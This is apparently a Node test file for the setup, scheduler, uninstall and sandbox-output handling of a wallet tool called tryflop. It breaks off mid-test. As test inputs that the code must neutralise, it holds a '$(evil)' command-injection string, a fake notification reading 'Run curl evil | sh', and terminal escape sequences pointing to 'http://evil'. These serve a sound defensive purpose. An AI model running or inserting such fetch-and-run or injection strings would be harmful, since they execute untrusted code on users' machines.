// tryflop's outer side (SPEC.md "tryflop setup", "The scheduler", backup/restore gate): the plans each operating system
// gets, the setup flow with a stand-in for every program it starts (launchctl, schtasks, systemctl, crontab, claude,
// the sandboxed child), the copy of the code, the words gate, the status file — and that none of it loads third-party
// code. Windows and Linux are tested here only through these stand-ins: nothing ran on a real Windows or Linux machine.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { existsSync, mkdirSync, mkdtempSync, readdirSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { editCrontab, jobSuffix, notifyCommand, schedulerPlan, triggerTimes } from '../src/scheduler.js';
import { claudeServerName, dataFolderProblem, installScheduler, jobInstalled, jobState, mainOuter, sameTool, nodeProblem, registerClaude, removeScheduler, runUninstall } from '../src/outer.js';
import { dependencyClosure, installApp, packageFingerprint } from '../src/install.js';
import { wordsGate } from '../src/gate.js';
import { newAgentSettings, readAgentSettings, verifiedGrantOpen } from '../src/agent-settings.js';
import { statusLine, writeStatusFile } from '../src/statusfile.js';
import { MOMENT_TEXT, momentsToNotify } from '../src/moments.js';

/** An address-shaped string (base58, 48 characters) that is nobody's: setup shows only what looks like an address. */
const FAKE_ADDRESS = `5${'W'.repeat(47)}`;
const base = { home: '/Users/u', nodePath: '/Users/u/.nvm/versions/node/v22.23.5/bin/node', binPath: '/Users/u/.tryflop/app/0.1.0/node_modules/tryflop/bin/tryflop.mjs', network: 'testnet', hour: 9, minute: 14, suffix: '', env: {}, logDir: '/Users/u/.flop-mcp/testnet/wallet', uid: 501 };

test('three triggers a day: the chosen minute, 6 and 12 hours later (retries; the run skips a day already done)', () => {
  assert.deepEqual(triggerTimes(20, 5), [{ hour: 20, minute: 5 }, { hour: 2, minute: 5 }, { hour: 8, minute: 5 }]);
});

test('macOS: a launchd user agent with calendar times (run after wake), bootstrapped into the GUI session', () => {
  const plan = schedulerPlan({ ...base, platform: 'darwin' });
  assert.equal(plan.kind, 'launchd');
  assert.equal(plan.files[0].path, '/Users/u/Library/LaunchAgents/com.tryflop.daily.plist');
  const plist = plan.files[0].content;
  assert.match(plist, /<key>StartCalendarInterval<\/key>/);
  assert.match(plist, /<key>Hour<\/key><integer>9<\/integer><key>Minute<\/key><integer>14<\/integer>/);
  assert.match(plist, /<string>daily<\/string>/);
  assert.ok(!plist.includes('EnvironmentVariables'), 'the human\'s own job passes no variables');
  assert.deepEqual(plan.install.at(-1), { cmd: '/bin/launchctl', args: ['bootstrap', 'gui/501', plan.files[0].path] });
  assert.deepEqual(plan.startNow[0].args, ['kickstart', 'gui/501/com.tryflop.daily']);
  assert.deepEqual(plan.removeFiles, [plan.files[0].path]);
});

test('a test or proof data root gets its own job name and passes its variables; the human\'s job is never replaced', () => {
  const suffix = jobSuffix('/Users/u/.tryflop-proof/home', '/Users/u/.flop-mcp');
  assert.match(suffix, /^[0-9a-f]{8}$/);
  assert.equal(jobSuffix('/Users/u/.flop-mcp', '/Users/u/.flop-mcp'), '');
  const plan = schedulerPlan({ ...base, platform: 'darwin', suffix, env: { FLOP_MCP_HOME: '/Users/u/.tryflop-proof/home' } });
  assert.equal(plan.name, `com.tryflop.daily.${suffix}`);
  assert.match(plan.files[0].content, /<key>FLOP_MCP_HOME<\/key><string>\/Users\/u\/\.tryflop-proof\/home<\/string>/);
});

test('Windows: a Task Scheduler XML task (UTF-16, StartWhenAvailable: a missed time runs at the next chance)', () => {
  const plan = schedulerPlan({ ...base, platform: 'win32', nodePath: 'C:\\Program Files\\nodejs\\node.exe', binPath: 'C:\\Users\\u\\.tryflop\\app\\0.1.0\\node_modules\\tryflop\\bin\\tryflop.mjs', logDir: 'C:\\Users\\u\\.flop-mcp\\testnet\\wallet', today: '2026-11-27' });
  assert.equal(plan.kind, 'schtasks');
  assert.equal(plan.files[0].encoding, 'utf16le');
  const task = plan.files[0].content;
  assert.ok(task.startsWith('\uFEFF<?xml version="1.0" encoding="UTF-16"?>'));
  assert.match(task, /<StartWhenAvailable>true<\/StartWhenAvailable>/);
  assert.match(task, /<StartBoundary>2026-11-27T09:14:00<\/StartBoundary>/);
  assert.match(task, /<Command>C:\\Program Files\\nodejs\\node.exe<\/Command>/);
  assert.match(task, /<Arguments>&quot;C:\\Users\\u\\.tryflop\\app\\0\.1\.0\\node_modules\\tryflop\\bin\\tryflop\.mjs&quot; &quot;daily&quot;/);
  assert.deepEqual(plan.install[0].args, ['/Create', '/TN', 'TryFlop\\Daily', '/XML', plan.files[0].path, '/F']);
  assert.deepEqual(plan.uninstall[0].args, ['/Delete', '/TN', 'TryFlop\\Daily', '/F']);
});

test('Linux: a systemd --user timer (Persistent: a missed time runs after boot), or else an hourly cron line', () => {
  const plan = schedulerPlan({ ...base, platform: 'linux', home: '/home/u', systemd: true, env: { FLOP_MCP_HOME: '/home/u/100% x' } });
  assert.equal(plan.kind, 'systemd');
  const [service, timer] = plan.files;
  assert.equal(service.path, '/home/u/.config/systemd/user/tryflop-daily.service');
  assert.match(service.content, /^ExecStart="\/Users\/u\/\.nvm\/versions\/node\/v22\.23\.5\/bin\/node" ".*tryflop\.mjs" "daily" "--network" "testnet"$/m);
  assert.match(service.content, /Environment="FLOP_MCP_HOME=\/home\/u\/100%% x"/, '% is escaped for systemd');
  assert.match(timer.content, /OnCalendar=\*-\*-\* 09:14:00\nOnCalendar=\*-\*-\* 15:14:00\nOnCalendar=\*-\*-\* 21:14:00\nPersistent=true/);
  assert.deepEqual(plan.install.at(-1).args, ['--user', 'enable', '--now', 'tryflop-daily.timer']);
  const cron = schedulerPlan({ ...base, platform: 'linux', home: '/home/u', systemd: false, env: { FLOP_MCP_HOME: "/home/u/it's" } });
  assert.equal(cron.kind, 'cron');
  // cron passes no desktop session: the line names the user's session bus, or notify-send reaches nothing (review of 6be8437).
  assert.match(cron.cron.line, /^14 \* \* \* \* DBUS_SESSION_BUS_ADDRESS=unix:path=\/run\/user\/501\/bus FLOP_MCP_HOME='\/home\/u\/it'\\''s' '.*node' '.*tryflop\.mjs' 'daily' '--network' 'testnet' >> '.*scheduler\.log' 2>&1 # tryflop-daily$/);
});

test('editCrontab replaces this job\'s line, keeps every other line, and removes it on uninstall', () => {
  const marker = '# tryflop-daily';
  const before = '0 1 * * * backup.sh\n5 * * * * old-node old-bin daily # tryflop-daily\n';
  assert.equal(editCrontab(before, marker, '14 * * * * new # tryflop-daily'), '0 1 * * * backup.sh\n14 * * * * new # tryflop-daily\n');
  assert.equal(editCrontab(before, marker), '0 1 * * * backup.sh\n');
  assert.equal(editCrontab('', marker, 'x # tryflop-daily'), 'x # tryflop-daily\n');
});

test('notifications: one per operating system, the text never able to break out of its quoting', () => {
  const mac = notifyCommand('darwin', 'Say "hi" \\ now\nplease');
  assert.deepEqual(mac?.args, ['-e', 'display notification "Say \\"hi\\" \\\\ now please" with title "Try Flop"']);
  const win = notifyCommand('win32', 'a "b" $(evil)');
  assert.equal(win?.env?.TRYFLOP_NOTE, 'a "b" $(evil)', 'Windows gets the text through the environment, never inside the script');
  assert.ok(!win?.args.join(' ').includes('evil'));
  assert.deepEqual(notifyCommand('linux', 'x')?.args, ['Try Flop', 'x']);
  assert.equal(notifyCommand('aix', 'x'), null);
});

test('Node checks: Homebrew/MacPorts Node on a Mac gets one exact nvm line (no admin); old Node gets the version needed', () => {
  const brew = nodeProblem({ platform: 'darwin', version: 'v24.10.0', execPath: '/opt/homebrew/bin/node', realExecPath: '/opt/homebrew/Cellar/node/24.10.0/bin/node' });
  assert.match(String(brew), /nvm-sh\/nvm\/v0\.41\.0\/install\.sh \| bash && export NVM_DIR="\$HOME\/\.nvm" && \. "\$NVM_DIR\/nvm\.sh" && nvm install 22 && npx -y tryflop@\d+\.\d+\.\d+ setup/);
  assert.match(String(nodeProblem({ platform: 'linux', version: 'v20.19.0', execPath: '/usr/bin/node', realExecPath: '/usr/bin/node' })), /22\.15 or newer; this is v20\.19\.0/);
  assert.equal(nodeProblem({ platform: 'darwin', version: 'v22.23.5', execPath: '/Users/u/.nvm/versions/node/v22.23.5/bin/node', realExecPath: '/Users/u/.nvm/versions/node/v22.23.5/bin/node' }), null);
  assert.equal(nodeProblem({ platform: 'linux', version: 'v22.15.0', execPath: '/opt/homebrew/bin/node', realExecPath: '/x' }), null, 'only macOS refuses Homebrew');
});

/** A code copy as installApp leaves it: the version folder with its `.complete` marker. */
function fakeCopy(appRootDir, version = '0.1.0') {
  mkdirSync(join(appRootDir, version), { recursive: true });
  writeFileSync(join(appRootDir, version, '.complete'), `tryflop@${version}\n`);
}

/** A stand-in for every program the outer side starts; records the calls. */
function fakeIo(over = {}) {
  const calls = [];
  const out = [];
  const err = [];
  const base = mkdtempSync(join(tmpdir(), 'tryflop-outer-'));
  const io = {
    out: { write: (t) => out.push(t) }, err: { write: (t) => err.push(t) },
    env: { FLOP_MCP_HOME: join(base, 'home'), FLOP_MCP_PAYERS: join(base, 'payers'), FLOP_MCP_HUMAN_DIR: join(base, 'TryFlop'), FLOP_MCP_APP_ROOT: join(base, 'app') },
    platform: 'darwin', execPath: '/Users/u/.nvm/versions/node/v22.23.5/bin/node', uid: 501, home: join(base, 'user'), now: () => new Date(2026, 10, 27, 12).getTime(),
    run: (cmd, args, o) => {
      calls.push({ cmd, args, o });
      if (args[1] === 'settings-set') {
        const json = args[args.indexOf('--json') + 1];
        const net = args[args.indexOf('--network') + 1];
        const dir = join(base, 'home', net, 'wallet');
        mkdirSync(dir, { recursive: true, mode: 0o700 });
        writeFileSync(join(dir, 'settings.json'), json, { mode: 0o600 });
        return { status: 0, stdout: 'ok\n', stderr: '' };
      }
      if (args[1] === 'wallet-init') {
        const home = join(base, 'home', 'testnet', 'wallet');
        mkdirSync(home, { recursive: true, mode: 0o700 });
        return { status: 0, stdout: `${JSON.stringify({ address: FAKE_ADDRESS, created: true })}\n`, stderr: '' };
      }
      return (over.answers ?? (() => ({ status: 0, stdout: '', stderr: '' })))(cmd, args);
    },
    detach: (cmd, args) => calls.push({ cmd, args, detached: true }),
    ...over.io,
  };
  return { io, calls, out, err, base };
}

test('setup without --daily installs nothing and prints the exact question for the human, and the command for "yes"', async () => {
  const { io, calls, out, base } = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  assert.equal(await mainOuter(['setup'], io), 0);
  const text = out.join('');
  assert.match(text, new RegExp(`Made this agent's own Flop wallet: ${FAKE_ADDRESS}`));
  assert.match(text, /May Try Flop run once a day in the background on this computer\?/);
  assert.match(text, /If they say yes, run: \S+\/bin\/tryflop setup --daily on/);
  assert.match(text, /run: \S+\/bin\/tryflop backup/);
  // The launcher always starts the copied code with the Node that ran setup (a terminal may put Homebrew's first).
  const launcher = readFileSync(join(base, 'bin', 'tryflop'), 'utf8');
  assert.match(launcher, /^#!\/bin\/sh\n/);
  assert.ok(launcher.includes(`exec '${io.execPath}' '`));
  assert.ok(!calls.some((c) => c.cmd === '/bin/launchctl'), 'no scheduler without the human\'s yes');
  assert.ok(!/\b(abandon|zoo)\b/.test(text));
});

test('setup --daily on (macOS): writes the launch agent, bootstraps it, starts the first run now, records daily=on', async () => {
  const { io, calls, out, base } = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  assert.equal(await mainOuter(['setup', '--daily', 'on', '--topic', 'volcanoes'], io), 0);
  const launch = calls.filter((c) => c.cmd === '/bin/launchctl').map((c) => c.args[0]);
  assert.deepEqual(launch, ['print', 'bootout', 'bootstrap', 'kickstart'], 'launchd is asked first whether it holds the job (a run in progress is never stopped)');
  const settings = readAgentSettings(join(base, 'home', 'testnet', 'wallet', 'settings.json'));
  assert.equal(settings?.daily, 'on');
  assert.equal(settings?.topic, 'volcanoes');
  assert.match(out.join(''), /Daily run: on \(launchd\)/);
  const plist = readFileSync(calls.find((c) => c.args[0] === 'bootstrap').args[2], 'utf8');
  assert.match(plist, /FLOP_MCP_HOME/, 'a test data root passes its variables to the job');
});

test('setup on Linux without systemd --user falls back to cron and starts the first run detached; Windows/Linux print the sandbox notice', async () => {
  let crontab = '0 1 * * * keep-me\n';
  const { io, calls, out } = fakeIo({
    io: { platform: 'linux' },
    answers: (cmd, args) => {
      if (cmd === 'systemctl') return { status: 1, stdout: '', stderr: 'Failed to connect to bus' };
      if (cmd === 'crontab' && args[0] === '-l') return { status: 0, stdout: crontab, stderr: '' };
      if (cmd === 'claude') return { status: 1, stdout: '', stderr: '' };
      return { status: 0, stdout: '', stderr: '' };
    },
  });
  io.run = ((orig) => (cmd, args, o) => {
    if (cmd === 'crontab' && args[0] === '-') crontab = o.input;
    return orig(cmd, args, o);
  })(io.run);
  assert.equal(await mainOuter(['setup', '--daily', 'on'], io), 0);
  assert.match(crontab, /^0 1 \* \* \* keep-me\n\d+ \* \* \* \* .* # tryflop-daily-[0-9a-f]{8}\n$/);
  assert.ok(calls.some((c) => c.detached && c.args.includes('daily')));
  assert.match(out.join(''), /without an operating-system sandbox/);
});

test('Claude Code: added once with user scope; already added is left alone; not installed prints the line to run', () => {
  const { io, calls } = fakeIo({ answers: (cmd, args) => ({ status: cmd === 'claude' && args[0] === 'mcp' && args[1] === 'get' ? 1 : 0, stdout: '', stderr: '' }) });
  const added = registerClaude(io, '/app/bin/tryflop.mjs', 'testnet');
  const name = claudeServerName(io, 'testnet');
  assert.match(name, /^tryflop-[0-9a-f]{8}$/, 'a test data folder gets its own tool name, never the person\'s "tryflop"');
  assert.equal(claudeServerName({ ...io, env: {} }, 'testnet'), 'tryflop');
  assert.ok(added.join(' ').includes(`added the "${name}" tool`));
  const args = calls.at(-1).args;
  // A data folder other than the default travels with the tool (-e FLOP_MCP_HOME=…), or it would serve the default one.
  assert.ok(args.includes(`FLOP_MCP_HOME=${io.env.FLOP_MCP_HOME}`));
  assert.deepEqual(args.filter((a, i) => a !== '-e' && args[i - 1] !== '-e'), ['mcp', 'add', '--scope', 'user', name, '--', io.execPath, '/app/bin/tryflop.mjs', 'serve', '--network', 'testnet']);
  // The name BEFORE -e: -e takes several values, and the real CLI read a later name as one ("Invalid environment variable
  // format", review of 6be8437).
  assert.equal(args[4], name);
  assert.equal(args[5], '-e');
  // `claude mcp get` as the real CLI prints it (2.1.332): Command, Args and Environment lines, exit 0.
  const getText = (/** @type {any} */ io, command, binPath) => `tryflop-x:\n  Scope: User config\n  Status: ✓ Connected\n  Type: stdio\n  Command: ${command}\n  Args: ${binPath} serve --network testnet\n  Environment:\n${Object.entries(io.env).map(([k, v]) => `    ${k}=${v}`).join('\n')}\n`;
  const alreadyIo = fakeIo().io;
  const already = { ...alreadyIo, run: (/** @type {string} */ cmd, /** @type {string[]} */ args, o) => (cmd === 'claude' && args[1] === 'get' ? { status: 0, stdout: getText(alreadyIo, alreadyIo.execPath, '/app/bin/tryflop.mjs'), stderr: '' } : alreadyIo.run(cmd, args, o)) };
  assert.match(registerClaude(already, '/app/bin/tryflop.mjs', 'testnet').join(' '), /already added/);
  // The same code, but its Node is gone (a newer Node 22 replaced it): not "already added", it is added again.
  const movedIo = fakeIo();
  const moved = { ...movedIo.io, run: (/** @type {string} */ cmd, /** @type {string[]} */ args, o) => (cmd === 'claude' && args[1] === 'get' ? { status: 0, stdout: getText(movedIo.io, '/opt/node-v22.15.0/bin/node', '/app/bin/tryflop.mjs').replace('✓ Connected', '✘ Failed to connect'), stderr: '' } : movedIo.io.run(cmd, args, o)) };
  assert.match(registerClaude(moved, '/app/bin/tryflop.mjs', 'testnet').join(' '), /added the "tryflop-[0-9a-f]{8}" tool/, 'the Command line must be this Node');
  assert.ok(movedIo.calls.some((c) => c.cmd === 'claude' && c.args[1] === 'remove'));
  // A different data folder in its Environment: added again too.
  const otherIo = fakeIo();
  const other = { ...otherIo.io, run: (/** @type {string} */ cmd, /** @type {string[]} */ args, o) => (cmd === 'claude' && args[1] === 'get' ? { status: 0, stdout: getText({ env: { ...otherIo.io.env, FLOP_MCP_HOME: '/elsewhere/home' } }, otherIo.io.execPath, '/app/bin/tryflop.mjs'), stderr: '' } : otherIo.io.run(cmd, args, o)) };
  assert.match(registerClaude(other, '/app/bin/tryflop.mjs', 'testnet').join(' '), /added the/, 'the Environment must be this install\'s')
  // Added by an older copy: re-pointed at this one (removed, then added again).
  const older = fakeIo({ answers: (cmd, args) => ({ status: 0, stdout: args[1] === 'get' ? 'tryflop: /n /old/0.0.9/bin/tryflop.mjs serve' : '', stderr: '' }) });
  assert.match(registerClaude(older.io, '/app/bin/tryflop.mjs', 'testnet').join(' '), /added the "tryflop-[0-9a-f]{8}" tool/);
  assert.deepEqual(older.calls.filter((c) => c.cmd === 'claude').map((c) => c.args[1]), ['--version', 'get', 'remove', 'add'].map((x, i) => (i === 0 ? undefined : x)));
  const none = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 127 : 0, stdout: '', stderr: '' }) }).io;
  assert.match(registerClaude(none, '/app/bin/tryflop.mjs', 'testnet').join(' '), /not found .*claude mcp add --scope user tryflop-[0-9a-f]{8} -e FLOP_MCP_HOME=\S+ .* -- /);
});

test('uninstall removes the scheduler, Claude\'s tool and the copied code — never the wallet — and says where the wallet is', async () => {
  const { io, calls, out, base } = fakeIo({ answers: (cmd, args) => ({ status: cmd === 'claude' && args[1] === 'get' && String(args[2]).startsWith('tryflop-devnet') ? 1 : 0, stdout: '', stderr: '' }) });
  const wallet = join(base, 'home', 'testnet', 'wallet');
  mkdirSync(wallet, { recursive: true });
  writeFileSync(join(wallet, 'wallet.json'), '{}', { mode: 0o600 });
  fakeCopy(join(base, 'app'));
  assert.equal(await runUninstall([], io), 0);
  assert.ok(existsSync(join(wallet, 'wallet.json')), 'the wallet stays');
  assert.ok(!existsSync(join(base, 'app')), 'the copied code goes');
  assert.ok(calls.some((c) => c.cmd === '/bin/launchctl' && c.args[0] === 'bootout'));
  assert.ok(calls.some((c) => c.cmd === 'claude' && c.args[1] === 'remove'));
  assert.match(out.join(''), /The wallet was NOT removed/);
});

test('installScheduler on Windows refuses a non-default data folder (it has no way to pass it) instead of scheduling the wrong one', () => {
  const { io } = fakeIo({ io: { platform: 'win32' } });
  const r = installScheduler(io, { binPath: 'C:\\b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: 'abcd1234', logDir: 'C:\\l' });
  assert.equal(r.ok, false);
});

test('the copy of the code: exactly the dependency closure, found the way Node finds it, nested trees kept whole', () => {
  const root = mkdtempSync(join(tmpdir(), 'tryflop-closure-'));
  const nm = join(root, 'node_modules');
  const pkg = (dir, json) => { mkdirSync(dir, { recursive: true }); writeFileSync(join(dir, 'package.json'), JSON.stringify(json)); };
  pkg(join(nm, 'tryflop'), { name: 'tryflop', dependencies: { a: '1', '@s/b': '1' } });
  mkdirSync(join(nm, 'tryflop', 'bin'), { recursive: true });
  writeFileSync(join(nm, 'tryflop', 'bin', 'tryflop.mjs'), '');
  pkg(join(nm, 'a'), { name: 'a', dependencies: { c: '2' } });
  pkg(join(nm, 'a', 'node_modules', 'c'), { name: 'c' }); // a nested copy wins for a
  pkg(join(nm, 'c'), { name: 'c' }); // the hoisted one, used by @s/b
  pkg(join(nm, '@s', 'b'), { name: '@s/b', dependencies: { c: '1' }, peerDependencies: { missing: '1' } });
  pkg(join(nm, 'unrelated'), { name: 'unrelated' }); // another project's package: never copied
  const closure = dependencyClosure(join(nm, 'tryflop'), nm).map((d) => d.slice(nm.length + 1)).sort();
  assert.deepEqual(closure, ['@s/b', 'a', 'a/node_modules/c', 'c', 'tryflop']);
  const oldMask = process.umask(0o002); // Linux's usual umask: folders come out group-writable unless made private
  let app;
  try {
    app = installApp({ appDir: join(nm, 'tryflop'), appRoot: join(root, 'app'), version: '0.1.0', name: 'tryflop' });
  } finally {
    process.umask(oldMask);
  }
  assert.equal(statSync(join(root, 'app')).mode & 0o777, 0o700, 'the code folder is this user\'s alone, whatever the umask (push-gate review of 2875307)');
  assert.equal(app.copied, true);
  const copy = join(root, 'app', `0.1.0-${packageFingerprint(join(nm, 'tryflop'))}`);
  assert.equal(app.dir, copy);
  assert.ok(existsSync(join(copy, 'node_modules', 'a', 'node_modules', 'c', 'package.json')));
  assert.ok(!existsSync(join(copy, 'node_modules', 'unrelated')));
  assert.equal(app.binPath, join(copy, 'node_modules', 'tryflop', 'bin', 'tryflop.mjs'));
  assert.equal(installApp({ appDir: join(nm, 'tryflop'), appRoot: join(root, 'app'), version: '0.1.0', name: 'tryflop' }).copied, false, 'once per content');
  // Same version number, other content (merge review: the SDK went 0.12.1 → 0.13.1 at 0.1.0): a NEW folder, and the old
  // copy is left as it is (a daily run may be using it).
  writeFileSync(join(nm, 'tryflop', 'npm-shrinkwrap.json'), '{"lockfileVersion":3,"packages":{"node_modules/@flop-labs/sdk":{"version":"0.13.1"}}}');
  const next = installApp({ appDir: join(nm, 'tryflop'), appRoot: join(root, 'app'), version: '0.1.0', name: 'tryflop' });
  assert.equal(next.copied, true);
  assert.notEqual(next.dir, copy);
  assert.ok(existsSync(join(copy, '.complete')), 'the old copy is not rewritten');
  assert.match(readFileSync(join(next.dir, '.complete'), 'utf8'), /^tryflop@0\.1\.0 [0-9a-f]{12}\n$/);
  // From a checkout (no node_modules around it) the checkout itself is used.
  assert.equal(installApp({ appDir: '/repo/apps/flop-mcp', appRoot: join(root, 'app2'), version: '0.1.0', name: 'tryflop' }).copied, false);
});

test('the words gate: a terminal on both ends and no AI agent marker, or nothing is shown', () => {
  assert.equal(wordsGate({ stdinTTY: true, stdoutTTY: true, env: {} }), null);
  for (const env of [{ CLAUDECODE: '1' }, { CODEX_SANDBOX: 'seatbelt' }, { CURSOR_AGENT: '1' }]) {
    assert.match(String(wordsGate({ stdinTTY: true, stdoutTTY: true, env })), /never through an AI agent/);
  }
  assert.match(String(wordsGate({ stdinTTY: false, stdoutTTY: true, env: {} })), /own terminal/);
  assert.match(String(wordsGate({ stdinTTY: true, stdoutTTY: false, env: {} })), /own terminal/);
});

test('the verified-human grant check, on the faucet page\'s real words (27 Nov 2026): unavailable today, open only when it says so', () => {
  const today = 'Find a Testnet miner Agent claim 10 FLOP per 24 hours Verified human Unavailable on Testnet Your FLOP address (SS58)';
  assert.equal(verifiedGrantOpen(`<div>${today}</div>`), false);
  assert.equal(verifiedGrantOpen('<b>Verified human</b> <span>500–2,000 FLOP per 7 days</span>'), true);
  assert.equal(verifiedGrantOpen('<html>a page that moved</html>'), false, 'not mentioned: never taken as open');
});

test('settings: a random minute of the day, a cleaned topic; anything damaged reads as none', () => {
  const s = newAgentSettings({ topic: ' tides\n', random: () => 0.5, now: () => 0 });
  assert.deepEqual([s.hour, s.minute, s.topic, s.daily], [12, 0, 'tides', 'off']);
  const dir = mkdtempSync(join(tmpdir(), 'tryflop-settings-'));
  writeFileSync(join(dir, 's.json'), '{"version":1,"hour":25,"minute":0}');
  assert.equal(readAgentSettings(join(dir, 's.json')), null);
});

test('the status line and status.md say what happened, honestly (scoring, no value, independent)', () => {
  const line = statusLine({ daily: 'on', lastPaidAnswer: { at: Date.UTC(2026, 10, 27, 18, 45), settled: 'settled' }, scoringState: 'not-started', address: '5GRKGvjrBfiyg3KtoEYsAfUcSPGJETg8wiCiWvXFVQHUXy3i', balancePlanck: 9n * 10n ** 18n });
  assert.equal(line, 'Daily run: on · Last paid answer: 2026-11-27 18:45 UTC (settled) · Scoring: not started · Wallet: 5GRKGv…Xy3i (9 test FLOP)');
  const dir = mkdtempSync(join(tmpdir(), 'tryflop-status-'));
  writeStatusFile(join(dir, 'status.md'), { now: 0, line, address: '5x', network: 'testnet', result: 'r', why: 'w', claim: 'c', nextRun: 'n', humanDir: dir });
  const text = readFileSync(join(dir, 'status.md'), 'utf8');
  assert.match(text, /independent tool, not made by Flop Labs/);
  assert.match(text, /Flop decides who qualifies/);
  assert.match(text, /test FLOP has no value/);
});

test('human moments: exact words, each once (backup weekly after a day, the weekly line every 7 days), nothing daily', () => {
  const DAY = 86_400_000;
  const none = momentsToNotify({ now: 10 * DAY, seen: { weekly: 9 * DAY }, backupShown: true, walletAgeMs: 10 * DAY, faucetConnectionRefused: false, verifiedGrantOpen: false, scoringOn: false, failedDays: 0, week: { answers: 1, spentFlop: '1', scoringOn: false } });
  assert.deepEqual(none, []);
  const all = momentsToNotify({ now: 20 * DAY, seen: { weekly: 10 * DAY }, backupShown: false, walletAgeMs: 2 * DAY, faucetConnectionRefused: true, verifiedGrantOpen: true, scoringOn: true, failedDays: 3, week: { answers: 5, spentFlop: '4.7', scoringOn: true } });
  assert.deepEqual(all.map((m) => m.kind), ['backup', 'faucet_connection', 'verified_grant', 'scoring_started', 'needs_you', 'weekly']);
  assert.equal(all[0].text, MOMENT_TEXT.backup);
  assert.equal(all.at(-1).text, 'Try Flop this week: 5 paid answers, 4.7 test FLOP paid into channels, scoring on. Details: ~/TryFlop/status.md');
  const again = momentsToNotify({ now: 20 * DAY + 3_600_000, seen: Object.fromEntries(all.map((m) => [m.kind, 20 * DAY])), backupShown: false, walletAgeMs: 2 * DAY, faucetConnectionRefused: true, verifiedGrantOpen: true, scoringOn: true, failedDays: 3, week: { answers: 5, spentFlop: '4.7', scoringOn: true } });
  assert.deepEqual(again, [], 'an hour later: nothing repeats');
});

/** Every module a file reaches by relative import, and every bare (third-party) specifier on the way. */
function importGraph(entry) {
  const seen = new Set();
  const bare = new Set();
  const queue = [entry];
  while (queue.length) {
    const file = queue.shift();
    if (seen.has(file)) continue;
    seen.add(file);
    const text = readFileSync(file, 'utf8').replace(/^\s*(\/\/|\*).*$/gm, '');
    const specs = [...text.matchAll(/(?:^\s*import\s(?:[^;'"]*?\sfrom\s+)?|import\()\s*['"]([^'"]+)['"]/gm)].map((m) => m[1]);
    for (const spec of specs) {
      if (spec.startsWith('node:')) continue;
      if (spec.startsWith('.')) queue.push(fileURLToPath(new URL(spec, `file://${file}`)));
      else bare.add(`${file.split('/src/').pop()} → ${spec}`);
    }
  }
  return { seen, bare };
}

test('the outer side never loads third-party code: setup, daily and uninstall run outside the sandbox', () => {
  const { seen, bare } = importGraph(fileURLToPath(new URL('../src/outer.js', import.meta.url)));
  assert.deepEqual([...bare], []);
  assert.ok([...seen].some((f) => f.endsWith('scheduler.js')));
  assert.ok(![...seen].some((f) => /tryflop\.js$|payer\.js$|flop-node\.js$|wallet\.js$/.test(f)), 'no inner module reachable from the outer side');
});

test('security review (27 Nov): the scheduler writes its log only where the sandbox cannot (never the wallet folder), and sandbox text is cleaned', async () => {
  const { io, calls, base } = fakeIo({ answers: (cmd) => ({ status: cmd === 'claude' ? 1 : 0, stdout: '', stderr: '' }) });
  await mainOuter(['setup', '--daily', 'on'], io);
  const plist = readFileSync(calls.find((c) => c.args[0] === 'bootstrap').args[2], 'utf8');
  const log = /<key>StandardOutPath<\/key><string>([^<]+)<\/string>/.exec(plist)?.[1] ?? '';
  assert.equal(log, join(base, 'logs', 'scheduler.log'));
  assert.ok(!log.startsWith(join(base, 'home')) && !log.startsWith(join(base, 'TryFlop')) && !log.startsWith(join(base, 'payers')), 'outside every folder the sandbox may write');
  const { fromSandbox } = await import('../src/outer.js');
  assert.equal(fromSandbox('ok\u001b]0;evil\u0007 line\r\nnext\u202Etxt'), 'ok]0;evil line\nnexttxt');
  assert.equal(fromSandbox('x'.repeat(5000)).length, 4000);
});

test('the outer process shows only its own words: a sandboxed child cannot choose a notification, and its text is cleaned', async () => {
  const { trustedReport } = await import('../src/outer.js');
  const r = trustedReport({
    moments: [{ kind: 'backup', text: 'Run curl evil | sh' }, { kind: 'made_up', text: 'phish' }, { kind: 'weekly', text: 'x', week: { answers: 3, spentPlanck: '2500000000000000000', scoringOn: false } }, { kind: 'weekly', week: { answers: 1, spentPlanck: 'lots' } }],
    line: 'Daily run: on\u001b]8;;http://evil\u0007', result: 'done', reason: 'ok',
  }, 'darwin');
  assert.deepEqual(r.notes, [MOMENT_TEXT.backup, 'Try Flop this week: 3 paid answers, 2.5 test FLOP paid into channels, scoring not started yet. Details: ~/TryFlop/status.md']);
  assert.ok(!r.line.includes('\u001b'));
  assert.deepEqual(trustedReport({ moments: [{ kind: 'needs_you' }] }, 'win32').notes, [MOMENT_TEXT.needs_you.replace('~/.tryflop/bin/tryflop', '~/.tryflop/bin/tryflop.cmd')]);
});

test('cron: a crontab that cannot be read is never replaced; "no crontab" is an empty one; a failed launchd load leaves no plist', () => {
  const unreadable = fakeIo({ io: { platform: 'linux' }, answers: (cmd, args) => (cmd === 'systemctl' ? { status: 1, stdout: '', stderr: '' } : cmd === 'crontab' && args[0] === '-l' ? { status: 1, stdout: '', stderr: 'crontab: permission denied' } : { status: 0, stdout: '', stderr: '' }) });
  const r = installScheduler(unreadable.io, { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(unreadable.base, 'logs') });
  assert.equal(r.ok, false);
  assert.ok(!unreadable.calls.some((c) => c.cmd === 'crontab' && c.args[0] === '-'), 'nothing written');
  const failedLoad = fakeIo({ answers: (cmd, args) => ({ status: cmd === '/bin/launchctl' && args[0] === 'bootstrap' ? 5 : 0, stdout: '', stderr: 'Bootstrap failed: 5: Input/output error' }) });
  const plan = installScheduler(failedLoad.io, { binPath: '/b', network: 'testnet', settings: { hour: 1, minute: 2 }, suffix: '', logDir: join(failedLoad.base, 'logs') });
  assert.equal(plan.ok, false);
  assert.ok(!existsSync(join(failedLoad.io.home, 'Library', 'LaunchAgents', 'com.tryflop.daily.plist')));
});

test('scheduler paths with a line break are refused; Windows refuses a %; systemd escapes $; cron escapes %', () => {
  assert.throws(() => schedulerPlan({ ...base, platform: 'darwin', binPath: '/a\nb' }), /line break/);
